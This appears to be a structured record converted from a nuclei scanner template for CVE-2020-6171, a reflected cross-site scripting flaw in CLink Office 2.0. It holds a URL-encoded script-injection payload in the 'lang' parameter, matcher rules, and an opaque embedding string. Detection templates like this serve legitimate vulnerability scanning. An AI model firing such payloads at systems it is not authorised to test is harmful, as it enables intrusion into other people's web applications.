# Slot: 4ce5c3adb2baa9b6
## Domain
security/nuclei/medium

## Invariant
CLink Office 2.0 - Cross-Site Scripting

## Context
tags: cve, cve2020, xss, clink-office, communilink, vuln
cwe: CWE-79
provenance: nuclei-templates/http/cves/2020/CVE-2020-6171.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}?lang=%22%3E%3C%2Fscript%3E%3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3E%3Cp%20class=%22&p=1']

## Gate
- word part=body values=['"></script><script>alert(document.domain)</script>'] cond=or
- word part=header values=['text/html'] cond=or
- status part=body values=[200] cond=or

## Embedding
6ukB/Rj99AbtBA/8EgYG+PcREgEGCgze7A0M6fXO+OrtABYIAPwGCBQF+QH47gAH9QkQ8P0FBQAMC+sL+BDHHgYA+/XvCvv3AhYWD/LoAvXtCf0I+AoGFBj/9PQr+eX4Igb8f+0E/P8b/fHpAQYGBxni+vH2/wgCEe0U+gMRDQ/7H/0FBRL6FPUGDu4EA/j3BSLxFvHuDR7hB94CBP37CAfy+if/ywcZBgQD9vzq/AD7DAkOAQTyIAP9+vYHBfby9AT/Efj+CekoFvgG6vYG6QT++QAW+Or97xYdAekO64n7+gz58Qj89BMjG/XVAgki6PcJCurz8wIGJvsB9AUJA9QKCQEQ/xD1CQDoD/z79PvwBAj4FQYF8Ab68hX75PUNCBfkGfjzJvoA/gvlAe4MEv0C9/oU/QAX9frs+fgS96D5DAfyAwzc7w8EDfr+/Bgh6gX+/vM6HAn7ABYBAvf4Dv4DAAEHEPf1Ae72A/cU+Rjt+P79CAgPCuv2+xj+EBPq

## Metadata
- source: marked
- severity: medium
